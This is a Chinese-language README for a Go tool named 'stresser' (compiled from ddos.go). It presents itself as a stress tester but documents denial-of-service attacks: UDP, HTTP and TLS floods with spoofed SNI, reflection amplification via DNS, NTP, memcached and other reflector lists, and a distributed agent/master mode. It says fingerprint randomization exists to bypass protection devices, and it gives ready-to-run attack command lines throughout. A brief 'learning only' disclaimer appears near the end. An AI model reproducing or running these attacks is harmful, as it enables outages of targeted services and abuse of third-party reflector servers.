# 现代网络压力测试工具 - 单字母命令行

## 概述

这是一个高性能的网络压力测试工具，支持多种攻击模式和优化技术。命令行参数已优化为单字母风格，同时支持大小写字母，方便快速使用。

## 单字母参数列表（支持大小写）

### 通用参数
- `-T/-t <目标>` - 目标 IP 或域名 (必需)
- `-p/-P <端口>` - 目标端口 (默认: 80)
- `-m/-M <模式>` - 模式: tcp/udp/http/reflect/loop/tlsflood (默认: tcp)
- `-c/-C <并发>` - 并发协程数 (默认: 100)
- `-d/-D <秒>` - 持续时间(秒) (默认: 10)
- `-s/-S <大小>` - 包大小(字节) (默认: 1024)
- `-r` - 每秒发包限制(0=无限制)
- `-f/-F <文件>` - 代理列表文件
- `-h/-H` - 显示帮助

### TCP/UDP 参数
- `-K/-k` - 随机源端口
- `-a/-A` - 自适应速率

### HTTP 参数
- `-V/-v <方法>` - HTTP 方法 (默认: GET)
- `-x/-X <路径>` - HTTP 路径 (默认: /)
- `-e/-E` - 启用 TLS (HTTPS)
- `-2` - 启用 HTTP/2

### 反射放大参数
- `-b/-B <类型>` - 反射类型: ntp/memcached/dns/ssdp/snmp/portmap
- `-l/-L <文件>` - 反射器列表文件

### TLS 洪水参数
- `-Q/-q <SNI>` - TLS SNI 值(用于伪造)
- `-z/-Z` - 启用TLS指纹随机化 (默认: true)

### 多进程参数
- `-n/-N <进程数>` - 进程数，0表示使用所有CPU核心 (默认: 1)
- `-O/-o` - 启用CPU绑定

### 高性能IO参数
- `-i/-I` - 启用io_uring（Linux 5.1+）
- `-u/-U` - 启用AF_XDP（Linux 4.18+）

### Agent 参数
- `-G/-g` - Agent 模式
- `-J/-j <地址>` - Master 地址

## 使用示例

### 基础UDP洪水（大写参数）
```bash
./stresser -T example.com -P 80 -M udp -C 100 -D 10
```

### 基础UDP洪水（小写参数）
```bash
./stresser -t example.com -p 80 -m udp -c 100 -d 10
```

### TLS洪水攻击（混合大小写）
```bash
./stresser -T example.com -P 443 -m tlsflood -Q fake.example.com -c 50
```

### HTTP洪水（带TLS和HTTP/2）
```bash
./stresser -t example.com -p 443 -m http -e -2 -c 200 -d 30
```

### 反射放大攻击（DNS）
```bash
./stresser -T dns.example.com -p 53 -m reflect -b dns -l reflectors.txt -d 60
```

### 多进程模式（使用所有CPU核心）
```bash
./stresser -T example.com -p 80 -m udp -c 50 -n 0 -d 30 -O
```

### 使用io_uring（Linux高性能IO）
```bash
./stresser -T example.com -p 80 -m udp -c 100 -i -d 10
```

### 完整参数示例
```bash
./stresser -T example.com -P 443 -m tlsflood -C 200 -D 60 -Q www.google.com -z -N 4 -O
```

## 长参数支持

除了单字母参数，工具还支持长参数格式，方便理解和记忆：

```bash
./stresser --target example.com --port 80 --mode udp --conn 100 --time 10
```

可用长参数：
- `--target` - 目标
- `--port` - 端口
- `--mode` - 模式
- `--conn` - 并发数
- `--time` - 时长
- `--size` - 包大小
- `--rate` - 速率限制
- `--proxyfile` - 代理文件
- `--randomport` - 随机端口
- `--adaptive` - 自适应
- `--http-method` - HTTP方法
- `--http-path` - HTTP路径
- `--tls` - 启用TLS
- `--http2` - 启用HTTP/2
- `--reflect-type` - 反射类型
- `--reflector-list` - 反射器列表
- `--tls-sni` - TLS SNI
- `--tls-randomize` - TLS随机化
- `--processes` - 进程数
- `--cpu-affinity` - CPU绑定
- `--io-uring` - io_uring
- `--af-xdp` - AF_XDP
- `--agent` - Agent模式
- `--master` - Master地址

## 参数字母调整说明

为避免字母冲突，部分参数字母进行了调整：
- 随机源端口: `-R/-r` → `-K/-k`
- HTTP方法: `-X/-x` → `-V/-v`
- TLS SNI: `-S/-s` → `-Q/-q`
- CPU绑定: `-C/-c` → `-O/-o`
- Agent模式: `-A/-a` → `-G/-g`
- Master地址: `-M/-m` → `-J/-j`

## 性能优化

工具支持多种性能优化技术：

1. **内存池** - 减少内存分配开销
2. **连接复用** - 减少连接建立开销
3. **批处理发送** - 减少系统调用
4. **多进程** - 利用多核CPU
5. **io_uring** - Linux 5.1+ 高性能IO（需要Linux系统）
6. **AF_XDP** - Linux 4.18+ 超高性能网络（需要Linux系统）

## 技术特性

- TLS指纹随机化 - 绕过防护设备
- 支持HTTP/2协议
- 多种反射放大攻击模式
- Agent分布式架构支持
- 实时统计和监控

## 注意事项

⚠️ 本工具仅供学习和研究使用，请勿用于非法用途！

- 确保目标允许进行性能测试
- 遵守当地法律法规
- 合理设置并发数和速率限制
- 避免对目标系统造成过大负载

## 编译

```bash
go build -o stresser.exe ddos.go iouring_stub.go
```

在Linux上如果要启用io_uring支持：
```bash
go build -o stresser ddos.go iouring_linux.go
```

## 技术支持

如有问题，请查阅项目文档或提交Issue。